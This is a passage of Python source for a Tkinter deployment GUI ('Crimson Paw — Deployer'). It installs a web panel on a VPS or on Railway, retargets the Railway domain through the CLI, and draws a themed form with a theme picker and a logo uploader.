            _, tail = self.ssh.run(f"tail -n 30 {RAILWAY_LOG} 2>/dev/null")
            raise RuntimeError("app never answered:\n" + tail[-1500:])

        code, _ = self.ssh.run(f"test -f {self.dir}/icebadger.db")
        self.log("[+] database present" if code == 0 else "[!] database missing")

    def discover_railway(self):
        """Resolve project / environment / service IDs from the Railway CLI.

        Prefers the linked project; otherwise falls back to the account's
        project list and inspects the first one.
        """
        proj = ""
        try:
            p = subprocess.run(["railway", "status", "--json"],
                               capture_output=True, text=True, timeout=120, shell=True)
            data = json.loads(p.stdout or "{}")
            proj = data.get("id") or ""
        except Exception as e:
            self.log(f"[!] could not read railway status ({e})")
            data = {}

        if not proj:
            try:
                p = subprocess.run(["railway", "list", "--json"],
                                   capture_output=True, text=True, timeout=120, shell=True)
                lst = json.loads(p.stdout or "[]")
                lst = lst if isinstance(lst, list) else lst.get("projects", [])
                if not lst:
                    self.log("[!] no Railway projects on this account")
                    return
                first = lst[0]
                proj = first.get("id", "")
                envs0 = [e["node"] for e in first.get("environments", {}).get("edges", [])]
                if not proj or not envs0:
                    self.log("[!] project has no environments")
                    return
                self.log(f"[*] using project {first.get('name', proj)}")
                p = subprocess.run(
                    ["railway", "status", "--json", "--project", proj,
                     "--environment", envs0[0].get("id", "")],
                    capture_output=True, text=True, timeout=120, shell=True)
                data = json.loads(p.stdout or "{}")
            except Exception as e:
                self.log(f"[!] could not list railway projects ({e})")
                return

        envs = [e["node"] for e in data.get("environments", {}).get("edges", [])]
        if not proj or not envs:
            self.log("[!] railway status returned no project/environment")
            return
        env = envs[0]
        svcs = [s["node"] for s in env.get("serviceInstances", {}).get("edges", [])]
        if not svcs:
            self.log("[!] no service found in the linked environment")
            return
        self.railway_ids = {
            "project": proj,
            "environment": env.get("id", ""),
            "service": svcs[0].get("serviceId") or svcs[0].get("id", ""),
        }
        self.log(f"[+] railway: {env.get('name', '?')} / "
                 f"{svcs[0].get('serviceName', '?')}")

    def point_railway_domain(self):
        """Repoint the *.up.railway.app domain at the app's port (5000).

        Railway routes its public PORT to ttyd, so the app cannot own it. The
        service domain has to be retargeted at 5000 instead, otherwise the
        public URL keeps showing the terminal.
        """
        if not self.railway:
            return
        ids = self.railway_ids
        if not (ids.get("project") and ids.get("environment") and ids.get("service")):
            self.log("[!] Railway IDs not given — set the domain target port to 5000 by hand")
            return
        self.set_pct(84)
        self.log("[*] Pointing the Railway domain at port 5000")
        # `railway domain` wants its flags AFTER the subcommand.
        base = ["railway", "domain", f"--project={ids['project']}",
                f"--environment={ids['environment']}", f"--service={ids['service']}"]
        try:
            p = subprocess.run(base, capture_output=True, text=True,
                               timeout=120, shell=True)
            out = (p.stdout or "") + (p.stderr or "")
            m = re.search(r"ID:\s*([0-9a-f-]{36})", out)
            if not m:
                self.log("[!] no service domain found to retarget")
                return
            dom_id = m.group(1)
            m2 = re.search(r"URL:\s*https?://([^\s]+)", out)
            dom = m2.group(1) if m2 else ""
            var = json.dumps({"i": {
                "domain": dom, "environmentId": ids["environment"],
                "serviceDomainId": dom_id, "serviceId": ids["service"],
                "targetPort": 5000}})
            q = ("mutation($i: ServiceDomainUpdateInput!) "
                 "{ serviceDomainUpdate(input: $i) }")
            p = subprocess.run(["railway", "api", q, "--variables", var],
                               capture_output=True, text=True, timeout=120, shell=True)
            if "true" in (p.stdout or ""):
                self.log("[+] domain now targets port 5000")
            else:
                self.log("[!] retarget failed — set the target port to 5000 in the dashboard")
        except Exception as e:
            self.log(f"[!] could not retarget domain: {e}")

    def run(self):
        self.detect()
        self.preflight()
        self.check_dns()
        if not self.railway:
            self.apt_prep()
        self.backup_existing()
        self.clone()
        self.restore_data()
        self.write_config()
        if self.railway:
            self.build_venv()
            self.init_db()
            self.start_app()
            self.point_railway_domain()
        else:
            self.run_presetup()
        self.verify()
        self.set_pct(100)
        if self.domain:
            url = f"https://{self.domain}"
        elif self.railway:
            url = self.railway_public_url()
        else:
            url = f"http://{self.ssh.host}"
        self.log("")
        self.log("=" * 58)
        self.log("  DEPLOYMENT COMPLETE")
        self.log(f"  Panel:    {url}")
        self.log("  Login:    admin")
        self.log("  Password: Sysadmin  (change it immediately)")
        if not self.domain and not self.railway:
            self.log("")
            self.log("  No domain set — reachable by IP for now; add a domain later.")
        elif not self.domain:
            self.log("")
            self.log("  Domain is optional — add it later and set deploy_host to match.")
        elif not self.railway:
            self.log("")
            self.log("  Cloudflare: A record -> server IP, Proxied (orange), SSL = Full")
        self.log("=" * 58)
        return url

    def railway_public_url(self):
        ids = self.railway_ids
        if not (ids.get("project") and ids.get("environment") and ids.get("service")):
            return ""
        try:
            p = subprocess.run(
                ["railway", "domain", f"--project={ids['project']}",
                 f"--environment={ids['environment']}", f"--service={ids['service']}"],
                capture_output=True, text=True, timeout=120, shell=True)
            m = re.search(r"URL:\s*(https?://\S+)", (p.stdout or "") + (p.stderr or ""))
            return m.group(1) if m else ""
        except Exception:
            return ""


# ═══════════════════════════════════════════════════════════════════════════════
#  GUI
# ═══════════════════════════════════════════════════════════════════════════════

# ── Themes ───────────────────────────────────────────────────────────────────
# Mirrors the palettes the panel ships with, so the installer previews exactly
# what the deployed panel will look like.
THEMES = {
    "crimson": dict(label="Crimson Blood", bg="#0a0709", panel="#161014", panel2="#1d1519",
                    panel3="#261b20", line="#2e1216", line_hi="#4e1a22", text="#f0ebed",
                    muted="#a49498", faint="#6b5c60", accent="#e50914", accent_hi="#ff2a35",
                    accent_dim="#7f0a10",
                    desc="Carbon dark with sharp ruby red accents."),
    "blue": dict(label="Cyber Blue", bg="#050a14", panel="#0d172e", panel2="#122040",
                 panel3="#182a52", line="#16264c", line_hi="#23407d", text="#e6f0ff",
                 muted="#8da2c0", faint="#5a6d8c", accent="#0084ff", accent_hi="#339cff",
                 accent_dim="#004a99",
                 desc="Metallic navy with electric sapphire accents."),
    "green": dict(label="Matrix Green", bg="#051208", panel="#0e2b16", panel2="#123a1e",
                  panel3="#174a27", line="#154522", line_hi="#1e6633", text="#e6ffed",
                  muted="#8dc09a", faint="#5b7d64", accent="#00e676", accent_hi="#33eb91",
                  accent_dim="#007a3d",
                  desc="Obsidian carbon with toxic matrix green neon."),
    "purple": dict(label="Phantom Purple", bg="#0a0514", panel="#1b0e36", panel2="#241347",
                   panel3="#2f1a5a", line="#311860", line_hi="#4a2491", text="#f3e8ff",
                   muted="#aa95c4", faint="#6f5c8a", accent="#a855f7", accent_hi="#be7bf9",
                   accent_dim="#6b21a8",
                   desc="Deep violet abyss with amethyst glows."),
    "amber": dict(label="Solar Amber", bg="#120c04", panel="#291b0b", panel2="#352311",
                  panel3="#432d16", line="#4a3114", line_hi="#734c1f", text="#fff8e6",
                  muted="#c4ad8d", faint="#8a765a", accent="#f59e0b", accent_hi="#fbbf24",
                  accent_dim="#a16207",
                  desc="Warm carbon slate with radiant golden amber."),
    "titanium": dict(label="Titanium Slate", bg="#0a0c10", panel="#191e26", panel2="#212832",
                     panel3="#2a323e", line="#28303d", line_hi="#3d495c", text="#f1f5f9",
                     muted="#94a3b8", faint="#5f6b7c", accent="#38bdf8", accent_hi="#7dd3fc",
                     accent_dim="#0369a1",
                     desc="Tactical stealth slate with cold titanium steel."),
}
DEFAULT_THEME = "titanium"

# Live palette — rebound by App.apply_theme().
BG = PANEL = PANEL2 = PANEL3 = LINE = LINE_HI = TEXT = MUTED = FAINT = ""
ACCENT = ACCENT_HI = ACCENT_DIM = ""
GREEN = "#22c55e"
AMBER = "#f59e0b"
RED = "#ef4444"

UI = "Segoe UI"
UI_SB = "Segoe UI Semibold"
MONO = "Cascadia Mono"
MONO_FALLBACK = "Consolas"


def _round(cv, x1, y1, x2, y2, r, **kw):
    """Draw a smooth rounded rectangle on a canvas."""
    pts = [x1 + r, y1, x2 - r, y1, x2, y1, x2, y1 + r, x2, y2 - r, x2, y2,
           x2 - r, y2, x1 + r, y2, x1, y2, x1, y2 - r, x1, y1 + r, x1, y1]
    return cv.create_polygon(pts, smooth=True, **kw)


def _walk(widget):
    yield widget
    for child in widget.winfo_children():
        yield from _walk(child)


def _recolor(widget):
    """Re-apply the live palette to every plain tk widget under `widget`."""
    for w in _walk(widget):
        cls = w.winfo_class()
        try:
            if cls in ("Frame", "Canvas", "Label", "Radiobutton"):
                cur = w.cget("bg")
                if cur == BG:
                    continue
                if cur in (PANEL, PANEL2, PANEL3):
                    w.configure(bg=PANEL if cur == PANEL else cur)
                else:
                    w.configure(bg=BG)
            if cls == "Label":
                fg = w.cget("fg")
                if fg in (TEXT, MUTED, FAINT, ACCENT_HI, ACCENT):
                    pass
                w.configure(fg=TEXT if fg == "#ffffff" else fg)
        except tk.TclError:
            pass


_LOGO_CACHE = {}


def _load_logo(size, source=None):
    """Return a Tk PhotoImage of the logo, or None if unavailable."""
    key = (size, source)
    if key in _LOGO_CACHE:
        return _LOGO_CACHE[key]
    try:
        from PIL import Image, ImageTk
        if source and os.path.exists(source):
            img = Image.open(source)
        else:
            img = Image.open(_asset("assets", "logo.png"))
        img = img.convert("RGBA")
        img.thumbnail((size, size), Image.LANCZOS)
        photo = ImageTk.PhotoImage(img)
        _LOGO_CACHE[key] = photo
        return photo
    except Exception:
        return None


class Button(tk.Canvas):
    """Flat rounded button with hover / disabled states."""

    def __init__(self, master, text, command, *, kind="primary", height=46,
                 font=(UI_SB, 11), radius=12, width=None):
        super().__init__(master, height=height, width=width or 0, bg=master["bg"],
                         highlightthickness=0, bd=0, cursor="hand2")
        self._text, self._command, self._kind = text, command, kind
        self._font, self._radius = font, radius
        self._state = "normal"
        self._hover = False
        self.bind("<Configure>", lambda e: self._draw())
        self.bind("<Enter>", self._on_enter)
        self.bind("<Leave>", self._on_leave)
        self.bind("<Button-1>", self._on_click)

    def _colors(self):
        if self._state == "disabled":
            return PANEL3, FAINT
        if self._kind == "ghost":
            return (PANEL3 if self._hover else PANEL2), (TEXT if self._hover else MUTED)
        if self._kind == "danger":
            return (RED if self._hover else "#c81e3c"), "#ffffff"
        return (ACCENT_HI if self._hover else ACCENT), "#ffffff"

    def _draw(self):
        self.delete("all")
        w, h = self.winfo_width(), self.winfo_height()
        if w < 4:
            return
        fill, fg = self._colors()
        _round(self, 1, 1, w - 1, h - 1, self._radius, fill=fill, outline="")
        self.create_text(w / 2, h / 2, text=self._text, fill=fg, font=self._font)

    def _on_enter(self, _):
        self._hover = True
        self._draw()

    def _on_leave(self, _):
        self._hover = False
        self._draw()

    def _on_click(self, _):
        if self._state == "normal":
            self._command()

    def set_text(self, text):
        self._text = text
        self._draw()

    def set_state(self, state):
        self._state = state
        self.configure(cursor="hand2" if state == "normal" else "arrow")
        self._draw()

    def retheme(self):
        self.configure(bg=self.master["bg"])
        self._draw()


class Field(tk.Frame):
    """Labelled input with a focus ring and an optional hint line."""

    def __init__(self, master, label, var, *, show=None, hint=None):
        super().__init__(master, bg=PANEL)
        tk.Label(self, text=label, bg=PANEL, fg=MUTED, font=(UI_SB, 8),
                 anchor="w").pack(fill="x")
        self.box = tk.Frame(self, bg=PANEL2, highlightthickness=1,
                            highlightbackground=LINE, highlightcolor=ACCENT)
        self.box.pack(fill="x", pady=(4, 0))
        self.entry = tk.Entry(
            self.box, textvariable=var, font=(UI, 10), bg=PANEL2, fg=TEXT,
            insertbackground=ACCENT_HI, relief="flat", bd=0, show=show or "")
        self.entry.pack(fill="x", padx=10, ipady=7)
        self.entry.bind("<FocusIn>", lambda e: self.box.configure(highlightbackground=ACCENT))
        self.entry.bind("<FocusOut>", lambda e: self.box.configure(highlightbackground=LINE))
        if hint:
            tk.Label(self, text=hint, bg=PANEL, fg=FAINT, font=(UI, 7),
                     anchor="w").pack(fill="x", pady=(3, 0))

    def retheme(self):
        self.configure(bg=PANEL)
        self.box.configure(bg=PANEL2, highlightbackground=LINE, highlightcolor=ACCENT)
        self.entry.configure(bg=PANEL2, fg=TEXT, insertbackground=ACCENT_HI)
        for w in self.winfo_children():
            if isinstance(w, tk.Label):
                w.configure(bg=PANEL, fg=MUTED)


class Segmented(tk.Canvas):
    """Two-option segmented switch."""

    def __init__(self, master, options, var, command):
        super().__init__(master, height=38, bg=PANEL, highlightthickness=0, bd=0)
        self.options, self.var, self.command = options, var, command
        self._hot = None
        self.bind("<Configure>", lambda e: self._draw())
        self.bind("<Button-1>", self._click)
        self.bind("<Motion>", self._move)
        self.bind("<Leave>", lambda e: self._set_hot(None))

    def _set_hot(self, v):
        self._hot = v
        self._draw()

    def _move(self, e):
        self._set_hot(self._hit(e.x))

    def _hit(self, x):
        w = self.winfo_width()
        return self.options[0][0] if x < w / 2 else self.options[1][0]

    def _click(self, e):
        self.var.set(self._hit(e.x))
        self.command()
        self._draw()

    def _draw(self):
        self.delete("all")
        w, h = self.winfo_width(), self.winfo_height()
        if w < 8:
            return
        _round(self, 1, 1, w - 1, h - 1, 9, fill=PANEL2, outline=LINE)
        half = w / 2
        for i, (val, label) in enumerate(self.options):
            x1 = 3 if i == 0 else half + 1
            x2 = half - 1 if i == 0 else w - 3
            sel = self.var.get() == val
            if sel:
                _round(self, x1, 3, x2, h - 3, 7, fill=ACCENT, outline="")
            fg = "#ffffff" if sel else (TEXT if self._hot == val else MUTED)
            self.create_text((x1 + x2) / 2, h / 2, text=label, fill=fg,
                             font=(UI_SB, 9))

    def retheme(self):
        self.configure(bg=PANEL)
        self._draw()


class Steps(tk.Canvas):
    """Horizontal step rail that lights up as the deploy advances."""

    NAMES = ["Connect", "Back up", "Clone", "Configure", "Build", "Verify", "Done"]
    AT = [0, 18, 26, 32, 40, 80, 100]

    def __init__(self, master):
        super().__init__(master, height=34, bg=PANEL, highlightthickness=0, bd=0)
        self._cur = -1
        self.bind("<Configure>", lambda e: self._draw())

    def update_to(self, pct):
        idx = 0
        for i, at in enumerate(self.AT):
            if pct >= at:
                idx = i
        if idx != self._cur:
            self._cur = idx
            self._draw()

    def _draw(self):
        self.delete("all")
        w = self.winfo_width()
        if w < 40:
            return
        n = len(self.NAMES)
        gap = w / n
        y = 12
        for i, name in enumerate(self.NAMES):
            cx = gap * i + gap / 2
            if i < self._cur:
                col, fg = GREEN, MUTED
            elif i == self._cur:
                col, fg = ACCENT, TEXT
            else:
                col, fg = LINE_HI, FAINT
            if i < n - 1:
                self.create_line(cx + 7, y, cx + gap - 7, y,
                                 fill=(GREEN if i < self._cur else LINE), width=1)
            self.create_oval(cx - 4, y - 4, cx + 4, y + 4, fill=col, outline="")
            self.create_text(cx, y + 15, text=name, fill=fg, font=(UI, 7))

    def retheme(self):
        self.configure(bg=PANEL)
        self._draw()


class Progress(tk.Canvas):
    def __init__(self, master):
        super().__init__(master, height=6, bg=PANEL, highlightthickness=0, bd=0)
        self._v = 0
        self.bind("<Configure>", lambda e: self._draw())

    def set(self, v):
        self._v = max(0, min(100, v))
        self._draw()

    def _draw(self):
        self.delete("all")
        w = self.winfo_width()
        if w < 4:
            return
        _round(self, 0, 0, w, 6, 3, fill=PANEL3, outline="")
        if self._v > 0:
            _round(self, 0, 0, max(6, w * self._v / 100), 6, 3, fill=ACCENT, outline="")

    def retheme(self):
        self.configure(bg=PANEL)
        self._draw()


def _draw_thumb(cv, x, y, w, h, t):
    """Paint a tiny mock panel in theme `t` for the preview thumbnail."""
    cv.create_rectangle(x, y, x + w, y + h, fill=t["bg"], outline=t["line"])
    cv.create_rectangle(x, y, x + w * 0.28, y + h, fill=t["panel"], outline="")
    cv.create_rectangle(x + w * 0.28, y, x + w, y + h * 0.16, fill=t["panel2"], outline="")
    cv.create_rectangle(x + w * 0.34, y + h * 0.3, x + w * 0.9, y + h * 0.42,
                        fill=t["panel3"], outline="")
    cv.create_rectangle(x + w * 0.34, y + h * 0.52, x + w * 0.66, y + h * 0.64,
                        fill=t["accent"], outline="")
    cv.create_oval(x + w * 0.34, y + h * 0.74, x + w * 0.4, y + h * 0.86,
                   fill=t["accent_hi"], outline="")
    cv.create_rectangle(x + w * 0.44, y + h * 0.78, x + w * 0.8, y + h * 0.82,
                        fill=t["muted"], outline="")


class ThemePicker(tk.Frame):
    """Dropdown showing each theme's exact name and a panel preview."""

    def __init__(self, master, var, command):
        super().__init__(master, bg=PANEL)
        self.var, self.command = var, command
        self.pop = None
        self.box = tk.Frame(self, bg=PANEL2, highlightthickness=1,
                            highlightbackground=LINE, cursor="hand2")
        self.box.pack(fill="x")
        self.preview = tk.Canvas(self.box, width=46, height=30, bg=PANEL2,
                                 highlightthickness=0, bd=0)
        self.preview.pack(side="left", padx=(8, 8), pady=6)
        self.name = tk.Label(self.box, text="", bg=PANEL2, fg=TEXT,
                             font=(UI_SB, 10), anchor="w")
        self.name.pack(side="left", fill="x", expand=True)
        self.arrow = tk.Label(self.box, text="\u25be", bg=PANEL2, fg=MUTED,
                              font=(UI, 11))
        self.arrow.pack(side="right", padx=10)
        for w in (self.box, self.preview, self.name, self.arrow):
            w.bind("<Button-1>", lambda e: self.toggle())
            w.bind("<Enter>", lambda e: self.box.configure(highlightbackground=ACCENT))
            w.bind("<Leave>", lambda e: self.box.configure(highlightbackground=LINE))
        self.refresh()

    def refresh(self):
        t = THEMES[self.var.get()]
        self.preview.delete("all")
        _draw_thumb(self.preview, 1, 1, 44, 28, t)
        self.name.configure(text=t["label"])

    def toggle(self):
        if self.pop and self.pop.winfo_exists():
            self._close()
            return
        self.pop = tk.Toplevel(self)
        self.pop.overrideredirect(True)
        self.pop.configure(bg=LINE)
        self.box.update_idletasks()
        x = self.box.winfo_rootx()
        y = self.box.winfo_rooty() + self.box.winfo_height() + 4
        self.pop.geometry(f"{self.box.winfo_width()}x{len(THEMES) * 56 + 2}+{x}+{y}")
        inner = tk.Frame(self.pop, bg=PANEL)
        inner.pack(fill="both", expand=True, padx=1, pady=1)
        for key, t in THEMES.items():
            self._row(inner, key, t)
        self.pop.bind("<FocusOut>", lambda e: self._close())
        self.pop.focus_set()

    def _row(self, parent, key, t):
        row = tk.Frame(parent, bg=PANEL, cursor="hand2")
        row.pack(fill="x", padx=4, pady=2)
        cv = tk.Canvas(row, width=52, height=34, bg=PANEL, highlightthickness=0, bd=0)
        cv.pack(side="left", padx=(4, 10), pady=4)
        _draw_thumb(cv, 1, 1, 50, 32, t)
        txt = tk.Frame(row, bg=PANEL)
        txt.pack(side="left", fill="x", expand=True)
        tk.Label(txt, text=t["label"], bg=PANEL, fg=TEXT, font=(UI_SB, 10),
                 anchor="w").pack(fill="x")
        tk.Label(txt, text=t["desc"], bg=PANEL, fg=MUTED, font=(UI, 8),
                 anchor="w").pack(fill="x")
        sel = tk.Label(row, text="\u2713" if self.var.get() == key else "", bg=PANEL,
                       fg=ACCENT_HI, font=(UI_SB, 11))
        sel.pack(side="right", padx=10)
        for w in (row, cv, txt, *txt.winfo_children(), sel):
            w.bind("<Button-1>", lambda e, k=key: self._choose(k))
            w.bind("<Enter>", lambda e, r=row: r.configure(bg=PANEL3))
            w.bind("<Leave>", lambda e, r=row: r.configure(bg=PANEL))

    def _choose(self, key):
        self.var.set(key)
        self.command(key)
        self.refresh()
        self._close()

    def _close(self):
        if self.pop and self.pop.winfo_exists():
            self.pop.destroy()
        self.pop = None

    def retheme(self):
        self.configure(bg=PANEL)
        self.box.configure(bg=PANEL2, highlightbackground=LINE)
        self.preview.configure(bg=PANEL2)
        self.name.configure(bg=PANEL2, fg=TEXT)
        self.arrow.configure(bg=PANEL2, fg=MUTED)
        self.refresh()


class App(tk.Tk):
    def __init__(self):
        super().__init__()
        self.title(f"Crimson Paw — Deployer {BUILD}")
        try:
            self.iconbitmap(_asset("app.ico"))
        except Exception:
            pass
        self.geometry("1060x960")
        self.minsize(980, 760)
        self.busy = False
        self.theme_name = DEFAULT_THEME
        self.brand_logo_path = None
        self._status_state = "idle"
        self.apply_theme(self.theme_name)
        self._style()
        self._dark_titlebar()
        self._build()

    def apply_theme(self, name):
        global BG, PANEL, PANEL2, PANEL3, LINE, LINE_HI, TEXT, MUTED, FAINT
        global ACCENT, ACCENT_HI, ACCENT_DIM
        t = THEMES[name]
        self.theme_name = name
        BG, PANEL, PANEL2, PANEL3 = t["bg"], t["panel"], t["panel2"], t["panel3"]
        LINE, LINE_HI, TEXT = t["line"], t["line_hi"], t["text"]
        MUTED, FAINT = t["muted"], t["faint"]
        ACCENT, ACCENT_HI, ACCENT_DIM = t["accent"], t["accent_hi"], t["accent_dim"]
        self.configure(bg=BG)
        if hasattr(self, "_style"):
            self._style()
        if hasattr(self, "logbox"):
            self._retheme_all()

    def _retheme_all(self):
        for w in _walk(self):
            if isinstance(w, (Button, Field, Segmented, Steps, Progress, ThemePicker)):
                w.retheme()
        for w in _walk(self):
            if isinstance(w, tk.Frame):
                cur = w.cget("bg")
                w.configure(bg=PANEL if cur in (PANEL, PANEL2, PANEL3) else BG)
            elif isinstance(w, tk.Label):
                w.configure(bg=PANEL if w.master.cget("bg") == PANEL else BG)
        self.logbox.configure(bg=PANEL2, fg=TEXT, insertbackground=ACCENT_HI,
                              selectbackground=ACCENT_DIM)
        for tag, color in (("ok", GREEN), ("warn", AMBER), ("err", RED),
                           ("info", MUTED), ("hi", ACCENT_HI)):
            self.logbox.tag_configure(tag, foreground=color)
        self._set_status(self._status_state)
        self._draw_logo()
        if hasattr(self, "logo_preview"):
            self.logo_preview.configure(bg=PANEL2, highlightbackground=LINE)
            self._draw_logo_preview()

    def _style(self):
        st = ttk.Style(self)
        try:
            st.theme_use("clam")
        except Exception:
            pass
        st.configure("Vertical.TScrollbar", background=PANEL3, troughcolor=PANEL2,
                     bordercolor=PANEL2, arrowcolor=MUTED, gripcount=0,
                     relief="flat", width=10)
        st.map("Vertical.TScrollbar", background=[("active", LINE_HI)])

    # ── window chrome ────────────────────────────────────────────────────────

    def _dark_titlebar(self):
        try:
            import ctypes
            self.update_idletasks()
            hwnd = ctypes.windll.user32.GetParent(self.winfo_id())
            on = ctypes.c_int(1)
            for attr in (20, 19):
                ctypes.windll.dwmapi.DwmSetWindowAttribute(
                    hwnd, attr, ctypes.byref(on), ctypes.sizeof(on))
        except Exception:
            pass

    # ── layout ───────────────────────────────────────────────────────────────

    def _build(self):
        self.columnconfigure(0, weight=1)
        self.rowconfigure(1, weight=3)
        self.rowconfigure(2, weight=2)

        self._header()

        top = tk.Frame(self, bg=PANEL, highlightthickness=1, highlightbackground=LINE)
        top.grid(row=1, column=0, sticky="nsew", padx=16, pady=8)
        bottom = tk.Frame(self, bg=PANEL, highlightthickness=1, highlightbackground=LINE)
        bottom.grid(row=2, column=0, sticky="nsew", padx=16, pady=(0, 8))

        self._form(top)
        self._console(bottom)
        self._statusbar()

    def _header(self):
        head = tk.Frame(self, bg=BG)
        head.grid(row=0, column=0, sticky="ew", padx=16, pady=(16, 4))
        head.columnconfigure(1, weight=1)

        self.mark = tk.Canvas(head, width=44, height=44, bg=BG, highlightthickness=0)
        self.mark.grid(row=0, column=0, rowspan=2, sticky="w")
        self._draw_logo()

        self.brand_lbl = tk.Label(head, text="Crimson Paw", bg=BG, fg=TEXT,
                                  font=(UI_SB, 15))
        self.brand_lbl.grid(row=0, column=1, sticky="sw", padx=12)
        tk.Label(head, text="Remote deployment console", bg=BG, fg=MUTED,
                 font=(UI, 9)).grid(row=1, column=1, sticky="nw", padx=12)

        self.pill = tk.Canvas(head, width=96, height=28, bg=BG, highlightthickness=0)
        self.pill.grid(row=0, column=2, rowspan=2, sticky="e")
        self._set_status("idle")

    def _draw_logo(self):
        self.mark.delete("all")
        photo = _load_logo(44, self.brand_logo_path)
        if photo:
            self.mark.create_image(22, 22, image=photo)
            self._logo_ref = photo
        else:
            _round(self.mark, 1, 1, 43, 43, 12, fill=ACCENT, outline="")
            self.mark.create_text(22, 23, text="🐾", font=(UI, 17))

    def _set_status(self, state):
        self._status_state = state
        colors = {"idle": (PANEL2, MUTED, "IDLE"),
                  "running": (ACCENT_DIM, ACCENT_HI, "RUNNING"),
                  "done": ("#123a22", GREEN, "COMPLETE"),
                  "failed": ("#3a1414", RED, "FAILED")}
        bg, fg, label = colors.get(state, colors["idle"])
        self.pill.delete("all")
        _round(self.pill, 1, 1, 95, 27, 13, fill=bg, outline=LINE)
        self.pill.create_oval(12, 11, 18, 17, fill=fg, outline="")
        self.pill.create_text(56, 14, text=label, fill=fg, font=(UI_SB, 8))

    def _form(self, parent):
        # Pinned footer first so it always reserves its space.
        foot = tk.Frame(parent, bg=PANEL)
        foot.pack(fill="x", padx=18, pady=(0, 14), side="bottom")
        self.btn = Button(foot, "Deploy", self.start, height=44)
        self.btn.pack(fill="x")

        # Scrollable so the form never clips when the window is short.
        holder = tk.Frame(parent, bg=PANEL)
        holder.pack(fill="both", expand=True, side="top")
        self._canvas = tk.Canvas(holder, bg=PANEL, highlightthickness=0, bd=0)
        vsb = ttk.Scrollbar(holder, orient="vertical", command=self._canvas.yview)
        self._canvas.configure(yscrollcommand=vsb.set)
        vsb.pack(side="right", fill="y")
        self._canvas.pack(side="left", fill="both", expand=True)
        self._canvas.bind_all("<MouseWheel>", self._wheel)

        # Two columns: connection on the left, appearance on the right.
        body = tk.Frame(self._canvas, bg=PANEL)
        win = self._canvas.create_window((0, 0), window=body, anchor="nw")
        body.bind("<Configure>", lambda e: self._canvas.configure(
            scrollregion=self._canvas.bbox("all")))
        self._canvas.bind("<Configure>",
                          lambda e: self._canvas.itemconfigure(win, width=e.width))
        body.columnconfigure(0, weight=1, uniform="col")
        body.columnconfigure(1, weight=1, uniform="col")

        pad = tk.Frame(body, bg=PANEL)
        pad.grid(row=0, column=0, columnspan=2, sticky="nsew", padx=18, pady=14)
        pad.columnconfigure(0, weight=1, uniform="col")
        pad.columnconfigure(1, weight=1, uniform="col")

        left = tk.Frame(pad, bg=PANEL)
        left.grid(row=0, column=0, sticky="nsew", padx=(0, 18))
        right = tk.Frame(pad, bg=PANEL)
        right.grid(row=0, column=1, sticky="nsew")

        self.var_platform = tk.StringVar(value="vps")
        self.var_ip = tk.StringVar()
        self.var_port = tk.StringVar(value="22")
        self.var_user = tk.StringVar(value="root")
        self.var_pass = tk.StringVar()
        self.var_domain = tk.StringVar()
        self.var_brand = tk.StringVar(value="CRIMSON PAW")
        self.var_theme = tk.StringVar(value=self.theme_name)
        self.var_brand.trace_add("write", lambda *_: self.brand_lbl.configure(
            text=self.var_brand.get().strip() or "Crimson Paw"))

        tk.Label(left, text="PLATFORM", bg=PANEL, fg=MUTED,
                 font=(UI_SB, 8), anchor="w").pack(fill="x")
        Segmented(left, [("vps", "VPS"), ("railway", "Railway")],
                  self.var_platform, self._toggle_railway).pack(fill="x", pady=(4, 12))

        Field(left, "HOST", self.var_ip,
              hint="Server IP, or Railway proxy host").pack(fill="x", pady=(0, 8))

        duo = tk.Frame(left, bg=PANEL)
        duo.pack(fill="x", pady=(0, 8))
        duo.columnconfigure(0, weight=1)
        duo.columnconfigure(1, weight=2)
        Field(duo, "SSH PORT", self.var_port).grid(row=0, column=0, sticky="ew", padx=(0, 8))
        Field(duo, "LOGIN", self.var_user).grid(row=0, column=1, sticky="ew")

        Field(left, "PASSWORD", self.var_pass, show="•").pack(fill="x", pady=(0, 8))
        Field(left, "DOMAIN", self.var_domain,
              hint="Optional — attach later").pack(fill="x")

        # ── Appearance (right column) ──
        tk.Label(right, text="APPEARANCE", bg=PANEL, fg=MUTED,
                 font=(UI_SB, 8), anchor="w").pack(fill="x")
        Field(right, "BRAND NAME", self.var_brand,
              hint="Panel header and page titles").pack(fill="x", pady=(4, 10))

        tk.Label(right, text="THEME", bg=PANEL, fg=MUTED,
                 font=(UI_SB, 8), anchor="w").pack(fill="x")
        self.swatches = ThemePicker(right, self.var_theme, self._pick_theme)
        self.swatches.pack(fill="x", pady=(4, 10))

        tk.Label(right, text="BRAND LOGO", bg=PANEL, fg=MUTED,
                 font=(UI_SB, 8), anchor="w").pack(fill="x")
        logo_row = tk.Frame(right, bg=PANEL)
        logo_row.pack(fill="x", pady=(4, 0))
        self.logo_preview = tk.Canvas(logo_row, width=48, height=48, bg=PANEL2,
                                      highlightthickness=1, highlightbackground=LINE,
                                      bd=0)
        self.logo_preview.pack(side="left")
        self.logo_preview.bind("<Button-1>", lambda e: self._pick_logo())
        side = tk.Frame(logo_row, bg=PANEL)
        side.pack(side="left", fill="x", expand=True, padx=10)
        self.logo_btn = Button(side, "Upload logo…", self._pick_logo,
                               kind="ghost", height=30, font=(UI, 9), radius=8)
        self.logo_btn.pack(fill="x")
        self.logo_name = tk.Label(side, text="PNG, JPG, SVG, WEBP or ICO",
                                  bg=PANEL, fg=FAINT, font=(UI, 8), anchor="w")
        self.logo_name.pack(fill="x", pady=(4, 0))
        self.logo_clear = tk.Label(logo_row, text="✕", bg=PANEL, fg=MUTED,
                                   font=(UI_SB, 10), cursor="hand2")
        self.logo_clear.bind("<Button-1>", lambda e: self._clear_logo())
        self._draw_logo_preview()

    def _wheel(self, e):
        try:
            self._canvas.yview_scroll(int(-e.delta / 120), "units")
        except Exception:
            pass

    def _pick_theme(self, name):
        # The picker chooses the theme for the *server*; the installer keeps its
        # own fixed look. Only refresh the dropdown label/preview.
        self.swatches.refresh()

    def _pick_logo(self):
        path = filedialog.askopenfilename(
            title="Choose a brand logo",
            filetypes=[("Images", "*.png *.jpg *.jpeg *.svg *.webp *.ico"),
                       ("All files", "*.*")])
        if not path:
            return
        ext = os.path.splitext(path)[1].lower()
        if ext not in (".png", ".jpg", ".jpeg", ".svg", ".webp", ".ico"):
            messagebox.showerror("Unsupported file",
                                 "Use PNG, JPG, SVG, WEBP or ICO.")
            return
        self.brand_logo_path = path
        self.logo_name.configure(text=os.path.basename(path), fg=MUTED)
        self.logo_clear.pack(side="right", padx=(6, 2))
        self._draw_logo()
        self._draw_logo_preview()

    def _clear_logo(self):
        self.brand_logo_path = None
